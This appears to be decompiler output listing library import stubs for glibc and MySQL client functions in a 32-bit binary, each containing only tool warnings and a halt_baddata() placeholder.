/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __ctype_b_loc@@GLIBC_2.3 */
  halt_baddata();
}



/* FUNCTION inet_aton @ 080660b4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_aton@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fclose @ 080660b8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fclose@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION ntohs @ 080660bc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ntohs@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fsync @ 080660c0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fsync@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memcpy @ 080660c4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memcpy(void *__dest,void *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memcpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_free_result @ 080660c8 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_free_result(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_free_result@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION fopen @ 080660cc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fopen@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION unlink @ 080660d0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* unlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION feof @ 080660d4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int feof(FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* feof@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcpy @ 080660d8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_affected_rows @ 080660dc */

/* WARNING: Control flow encountered bad instruction data */

void mysql_affected_rows(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_affected_rows@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION printf @ 080660e0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* printf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION ctime @ 080660e4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * ctime(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ctime@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION bind @ 080660e8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* bind@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atol @ 080660ec */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atoi @ 080660f0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atoi@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcasecmp @ 080660f4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcasecmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION close @ 080660f8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* close@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fwrite @ 080660fc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fwrite@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fprintf @ 08066100 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strstr @ 08066104 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strstr(char *__haystack,char *__needle)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strstr@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION time @ 08066108 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* time@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION malloc @ 0806610c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* malloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostname @ 08066110 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_init @ 08066114 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_init(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_init@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION strtok @ 08066118 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strtok(char *__s,char *__delim)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtok@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION poll @ 0806611c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* poll@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sleep @ 08066120 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint sleep(uint __seconds)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sleep@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_real_query @ 08066124 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_real_query(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_real_query@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION readlink @ 08066128 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* readlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcat @ 0806612c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION puts @ 08066130 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int puts(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* puts@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvmsg @ 08066134 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setsockopt @ 08066138 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION rand @ 0806613c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int rand(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* rand@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sscanf @ 08066140 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sscanf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __fxstat @ 08066144 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __fxstat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gmtime @ 08066148 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * gmtime(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gmtime@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_real_connect @ 0806614c */

/* WARNING: Control flow encountered bad instruction data */

void mysql_real_connect(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_real_connect@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION htonl @ 08066150 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htonl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncmp @ 08066154 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION munmap @ 08066158 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* munmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_errno @ 0806615c */

/* WARNING: Control flow encountered bad instruction data */

void mysql_errno(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_errno@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION getsockopt @ 08066160 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mtrace @ 08066164 */

/* WARNING: Control flow encountered bad instruction data */

void mtrace(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mtrace@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION snprintf @ 08066168 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* snprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strdup @ 0806616c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strdup@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostbyname @ 08066170 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostbyname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvfrom @ 08066174 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvfrom@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcmp @ 08066178 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_error @ 0806617c */

/* WARNING: Control flow encountered bad instruction data */

void mysql_error(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_error@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION setenv @ 08066180 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION exit @ 08066184 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* exit@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_fetch_row @ 08066188 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_fetch_row(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_fetch_row@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION mysql_close @ 0806618c */

/* WARNING: Control flow encountered bad instruction data */

void mysql_close(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_close@@libmysqlclient_14 */
  halt_baddata();
}


